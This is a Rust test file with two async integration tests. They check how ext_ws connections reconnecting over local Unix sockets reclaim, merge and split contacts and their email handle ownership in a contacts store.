#[tokio::test(flavor = "multi_thread")]
async fn ext_ws_reconnect_two_connections_sequential_reclaim_converges() {
    // Store writes are serialized by the write mutex + `BEGIN IMMEDIATE`; SQL idempotency is
    // covered deterministically in `steve-store` (`merge_proposals::tests`, `account_rows::tests`).
    // Here we verify two independent `ext_ws` connections reconnecting sequentially converge on
    // a single merge, one open proposal, and single handle ownership on `me`.
    use steve_channel_api::{IdentityKey, IdentityKeyKind};
    use steve_modules::accounts::{Hints, identify};
    use steve_store::testkit::modules::connections_pairing as acc_fixture;

    let h = Harness::new();
    let tmp = tempfile::tempdir().unwrap();
    let sock1 = tmp.path().join("conc-self-1.sock");
    let sock2 = tmp.path().join("conc-self-2.sock");
    let who = caller(WS, ME);

    // 1. Connect two DelegatedUser `ext_ws` connections with distinct primary IDs on the same realm.
    let fake1_init = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake1_init.set_self_principal(PrincipalRef::human(DEFAULT_OWNER_ID, "Owner One"));
    let srv1_init = UnixChannelServer::bind(&sock1, fake1_init.clone()).expect("bind srv1 init");
    let conn1 = h.connect_unix(ext_ws::ADAPTER, &sock1, json!({})).await;
    eventually("srv1 init ready", || async {
        h.channels.drivers().get(&conn1).is_some() && fake1_init.subscriber_count() > 0
    })
    .await;

    let fake2_init = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake2_init.set_self_principal(PrincipalRef::human("u_owner_2", "Owner Two"));
    let srv2_init = UnixChannelServer::bind(&sock2, fake2_init.clone()).expect("bind srv2 init");
    let conn2 = h.connect_unix(ext_ws::ADAPTER, &sock2, json!({})).await;
    eventually("srv2 init ready", || async {
        h.channels.drivers().get(&conn2).is_some() && fake2_init.subscriber_count() > 0
    })
    .await;

    // 2. Pause both cleanly so we can swap servers declaring overlapping post-connect keys.
    h.conns.patch(&who, &conn1, Some(true), None).unwrap();
    h.conns.patch(&who, &conn2, Some(true), None).unwrap();
    h.flush_events().await;
    eventually("both feeds paused", || async {
        h.channels.drivers().get(&conn1).is_none() && h.channels.drivers().get(&conn2).is_none()
    })
    .await;
    drop(srv1_init);
    drop(srv2_init);

    let me_id = acc_fixture::owner_contact(h.env.store(), ME)
        .unwrap()
        .as_str()
        .expect("me")
        .to_string();

    let (claimable, confirmed) = h
        .env
        .store()
        .write(|tx| {
            let c = identify(
                tx,
                WS,
                ME,
                ext_ws::SYSTEM,
                "fake-realm-1:stable:on_ext_conc_claim",
                &Hints::default(),
            )?
            .party_id;
            let m = identify(
                tx,
                WS,
                ME,
                ext_ws::SYSTEM,
                "fake-realm-1:stable:on_ext_conc_conf",
                &Hints::default(),
            )?
            .party_id;
            Ok::<_, steve_modules::ApiError>((c, m))
        })
        .unwrap();
    acc_fixture::confirm_contact(h.env.store(), &confirmed).expect("confirm manual");

    let fake1_next = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake1_next.set_self_principal(
        PrincipalRef::human(DEFAULT_OWNER_ID, "Owner One")
            .with_cross_app_key(IdentityKey::new(
                IdentityKeyKind::UnionId,
                "on_ext_conc_claim",
            ))
            .with_cross_app_key(IdentityKey::new(
                IdentityKeyKind::UnionId,
                "on_ext_conc_conf",
            ))
            .with_cross_app_key(IdentityKey::new(
                IdentityKeyKind::Email,
                "ext_conc@example.com",
            )),
    );
    let _srv1_next = UnixChannelServer::bind(&sock1, fake1_next.clone()).expect("bind srv1 next");

    let fake2_next = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake2_next.set_self_principal(
        PrincipalRef::human("u_owner_2", "Owner Two")
            .with_cross_app_key(IdentityKey::new(
                IdentityKeyKind::UnionId,
                "on_ext_conc_claim",
            ))
            .with_cross_app_key(IdentityKey::new(
                IdentityKeyKind::UnionId,
                "on_ext_conc_conf",
            ))
            .with_cross_app_key(IdentityKey::new(
                IdentityKeyKind::Email,
                "ext_conc@example.com",
            ))
            .with_cross_app_key(IdentityKey::new(
                IdentityKeyKind::Email,
                "ext_conc_2@example.com",
            )),
    );
    let _srv2_next = UnixChannelServer::bind(&sock2, fake2_next.clone()).expect("bind srv2 next");

    // 3. Resume conn1 first and wait until its reclaim has completed, then resume conn2.
    h.conns.patch(&who, &conn1, Some(false), None).unwrap();
    h.flush_events().await;
    eventually("conn1 ready and reclaim converged", || async {
        h.channels
            .drivers()
            .get(&conn1)
            .is_some_and(|b| b.effective_hello().auth_state == AuthState::Ready)
            && fake1_next.subscriber_count() > 0
            && acc_fixture::party_status(h.env.store(), &claimable).ok() == Some(json!("merged"))
            && acc_fixture::open_merge_proposals(h.env.store(), &confirmed, &me_id)
                .ok()
                .is_some_and(|v| v.len() == 1)
            && h.env
                .store()
                .read(|r| steve_store::Accounts(r).by_handle(WS, "email", "ext_conc@example.com"))
                .ok()
                .flatten()
                .is_some()
    })
    .await;

    h.conns.patch(&who, &conn2, Some(false), None).unwrap();
    h.flush_events().await;
    eventually("conn2 ready and reclaimed its own key", || async {
        h.channels
            .drivers()
            .get(&conn2)
            .is_some_and(|b| b.effective_hello().auth_state == AuthState::Ready)
            && fake2_next.subscriber_count() > 0
            && h.env
                .store()
                .read(|r| steve_store::Accounts(r).by_handle(WS, "email", "ext_conc_2@example.com"))
                .ok()
                .flatten()
                .is_some()
    })
    .await;

    assert_eq!(
        acc_fixture::merge_count(h.env.store(), &claimable, &me_id).unwrap(),
        1
    );
    assert_eq!(
        acc_fixture::merged_into(h.env.store(), &claimable).unwrap(),
        json!(me_id)
    );
    assert_eq!(
        acc_fixture::party_status(h.env.store(), &confirmed).unwrap(),
        json!("active")
    );
    assert_eq!(
        acc_fixture::open_merge_proposals(h.env.store(), &confirmed, &me_id)
            .unwrap()
            .len(),
        1
    );
    // Primary key guarantees <= 1 handle row; assert it is present and owned by `me_id`.
    assert_eq!(
        acc_fixture::handle_row_count(h.env.store(), WS, "email", "ext_conc@example.com").unwrap(),
        1
    );
    let email_acc = h
        .env
        .store()
        .read(|r| steve_store::Accounts(r).by_handle(WS, "email", "ext_conc@example.com"))
        .unwrap()
        .expect("email acc");
    assert_eq!(
        acc_fixture::party_for_account(h.env.store(), &email_acc).unwrap(),
        json!(me_id)
    );
    let email_acc_2 = h
        .env
        .store()
        .read(|r| steve_store::Accounts(r).by_handle(WS, "email", "ext_conc_2@example.com"))
        .unwrap()
        .expect("conn2 email acc");
    assert_eq!(
        acc_fixture::party_for_account(h.env.store(), &email_acc_2).unwrap(),
        json!(me_id)
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn ext_ws_reconnect_skips_contact_previously_split_from_me() {
    use steve_channel_api::{IdentityKey, IdentityKeyKind};
    use steve_modules::accounts::{Hints, identify, ports};
    use steve_modules::contacts::merge::split_tx;
    use steve_store::base::Viewer;
    use steve_store::testkit::modules::connections_pairing as acc_fixture;
    use steve_store::{Accounts, ContactMerges};

    let h = Harness::new();
    let tmp = tempfile::tempdir().unwrap();
    let sock = tmp.path().join("split-skip.sock");
    let who = caller(WS, ME);

    let fake_init = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake_init.set_self_principal(PrincipalRef::human(DEFAULT_OWNER_ID, "Owner One"));
    let srv_init = UnixChannelServer::bind(&sock, fake_init.clone()).expect("bind srv init");
    let conn = h.connect_unix(ext_ws::ADAPTER, &sock, json!({})).await;
    eventually("ext_ws init ready", || async {
        h.channels.drivers().get(&conn).is_some() && fake_init.subscriber_count() > 0
    })
    .await;

    h.conns.patch(&who, &conn, Some(true), None).unwrap();
    h.flush_events().await;
    eventually("ext_ws paused for split setup", || async {
        h.channels.drivers().get(&conn).is_none()
    })
    .await;
    drop(srv_init);

    let me_id = acc_fixture::owner_contact(h.env.store(), ME)
        .unwrap()
        .as_str()
        .expect("me")
        .to_string();
    let split_contact = h
        .env
        .store()
        .write(|tx| {
            Ok::<_, steve_modules::ApiError>(
                identify(
                    tx,
                    WS,
                    ME,
                    ext_ws::SYSTEM,
                    "fake-realm-1:stable:on_ext_split_claim",
                    &Hints::default(),
                )?
                .party_id,
            )
        })
        .unwrap();
    let split_acc = h
        .env
        .store()
        .read(|r| {
            Accounts(r).by_handle(WS, ext_ws::SYSTEM, "fake-realm-1:stable:on_ext_split_claim")
        })
        .unwrap()
        .expect("split contact account");

    // 1. Reconnect claims the unconfirmed contact into `me`.
    let fake_mid = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake_mid.set_self_principal(
        PrincipalRef::human(DEFAULT_OWNER_ID, "Owner One").with_cross_app_key(IdentityKey::new(
            IdentityKeyKind::UnionId,
            "on_ext_split_claim",
        )),
    );
    let srv_mid = UnixChannelServer::bind(&sock, fake_mid.clone()).expect("bind srv mid");
    h.conns.patch(&who, &conn, Some(false), None).unwrap();
    h.flush_events().await;
    eventually("ext_ws claimed contact on reconnect", || async {
        h.channels
            .drivers()
            .get(&conn)
            .is_some_and(|b| b.effective_hello().auth_state == AuthState::Ready)
            && fake_mid.subscriber_count() > 0
            && acc_fixture::party_status(h.env.store(), &split_contact).ok()
                == Some(json!("merged"))
    })
    .await;

    // 2. Pause and split the merge back to its original contact.
    h.conns.patch(&who, &conn, Some(true), None).unwrap();
    h.flush_events().await;
    eventually("ext_ws paused for split", || async {
        h.channels.drivers().get(&conn).is_none()
    })
    .await;
    drop(srv_mid);

    let mg_id = h
        .env
        .store()
        .read(|r| ContactMerges(r).of_contact(WS, &me_id))
        .unwrap()
        .into_iter()
        .find(|(_, _, _, split)| split.is_none())
        .map(|(id, _, _, _)| id)
        .expect("merge id into me");
    let hook_ports = ports();
    h.env
        .store()
        .write(|tx| split_tx(tx, &hook_ports.hooks, &Viewer::bare(WS, ME), ME, &mg_id))
        .expect("split merge");
    assert_eq!(
        (
            acc_fixture::party_status(h.env.store(), &split_contact).unwrap(),
            acc_fixture::merged_into(h.env.store(), &split_contact).unwrap(),
            acc_fixture::party_for_account(h.env.store(), &split_acc).unwrap(),
        ),
        (json!("active"), Value::Null, json!(split_contact))
    );

    // 3. Reconnect again with the same key plus a marker email proving reclaim_self ran.
    let fake_after = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake_after.set_self_principal(
        PrincipalRef::human(DEFAULT_OWNER_ID, "Owner One")
            .with_cross_app_key(IdentityKey::new(
                IdentityKeyKind::UnionId,
                "on_ext_split_claim",
            ))
            .with_cross_app_key(IdentityKey::new(
                IdentityKeyKind::Email,
                "ext_split_marker@example.com",
            )),
    );
    let _srv_after = UnixChannelServer::bind(&sock, fake_after.clone()).expect("bind srv after");
    h.conns.patch(&who, &conn, Some(false), None).unwrap();
    h.flush_events().await;
    eventually("ext_ws reconnected and processed marker key", || async {
        h.channels
            .drivers()
            .get(&conn)
            .is_some_and(|b| b.effective_hello().auth_state == AuthState::Ready)
            && fake_after.subscriber_count() > 0
            && h.env
                .store()
                .read(|r| Accounts(r).by_handle(WS, "email", "ext_split_marker@example.com"))
                .ok()
                .flatten()
                .is_some()
    })
    .await;

    assert_eq!(
        acc_fixture::party_status(h.env.store(), &split_contact).unwrap(),
        json!("active")
    );
    assert_eq!(
        acc_fixture::merged_into(h.env.store(), &split_contact).unwrap(),
        Value::Null
    );
    assert_eq!(
        acc_fixture::merge_count(h.env.store(), &split_contact, &me_id).unwrap(),
        1
    );
    assert!(
        acc_fixture::open_merge_proposals(h.env.store(), &split_contact, &me_id)
            .unwrap()
            .is_empty()
    );
    assert_eq!(
        acc_fixture::party_for_account(h.env.store(), &split_acc).unwrap(),
        json!(split_contact)
    );
}
